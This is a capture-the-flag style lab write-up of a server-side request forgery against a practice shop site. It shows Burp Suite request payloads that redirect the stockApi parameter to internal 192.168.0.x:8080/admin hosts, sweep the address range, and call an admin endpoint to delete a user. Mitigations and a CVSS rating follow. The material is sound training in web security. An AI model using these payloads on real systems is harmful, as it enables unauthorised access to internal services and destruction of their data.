# Title: Server-Side Request Forgery (SSRF) Against Another Back-End System

## Description
The application is vulnerable to Server-Side Request Forgery in the stock-check functionality. The `stockApi` parameter accepts a full, client-supplied URL that the server fetches without validation. Because the server sits within an internal network, an attacker can supply URLs targeting other back-end hosts that are not directly reachable from the internet.

By sweeping the internal IP range on the admin port, an attacker can locate an internal administration interface on a neighbouring back-end system and perform privileged actions such as deleting a user.

## Steps to Exploit
1. Browse to a product and click "Check stock".
2. Intercept the `POST /product/stock` request in Burp Suite.
3. Set the `stockApi` parameter to `http://192.168.0.1:8080/admin`.
4. Send the request to **Intruder** and place a payload position on the final IP octet.
5. Run a numeric sweep (1–255) and identify the host returning HTTP 200 (the admin interface).
6. Set `stockApi` to `http://192.168.0.<HIT>:8080/admin/delete?username=carlos` to delete the user.

## Proof of Concept

**Original request:**
```
POST /product/stock HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
```

**Sweeping the internal range (Intruder payload position on the last octet):**
```
stockApi=http://192.168.0.§1§:8080/admin
```

**Performing the privileged action on the discovered host:**
```
stockApi=http://192.168.0.<HIT>:8080/admin/delete?username=carlos
```

A single octet value returns HTTP 200 with the admin interface, confirming an internal back-end system was reached via SSRF. Issuing the delete request on that host removes `carlos` and solves the lab.

![12201](images/12201.png)
![12202](images/12202.png)
![12203](images/12203.png)
![12204](images/12204.png)
![12205](images/12205.png)
![12206](images/12206.png)

## Impact
- Discovery of and access to internal back-end systems that are not exposed externally.
- Access to an internal admin interface enabling user deletion and data modification.
- Use of the vulnerable server as a pivot to attack the internal network.
- Loss of confidentiality, integrity, and availability across internal systems.

## Mitigation / Remediation
1. Do not accept full URLs from the client; reference back-end services by a server-side identifier or allow-list.
2. Enforce a strict allow-list of permitted hosts/ports/schemes for server-side requests.
3. Block requests to internal/private address ranges (RFC 1918), loopback, and link-local addresses.
4. Segment internal networks and require authentication on all internal admin interfaces.
5. Apply egress filtering so application servers cannot freely initiate internal connections.

## CVSS Score
**CVSS v3.1 Score: 9.1 (Critical)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely via an HTTP request.
- **Attack Complexity: Low** — A straightforward automated range sweep.
- **Privileges Required: None** — No authentication required.
- **User Interaction: None** — Fully attacker-driven.
- **Scope: Unchanged** — Impact assessed within the application/host context.
- **Confidentiality Impact: High** — Full access to the internal admin interface and its data.
- **Integrity Impact: High** — Privileged actions such as user deletion on the back-end system.
- **Availability Impact: None** — Not primarily a service-disruption attack.
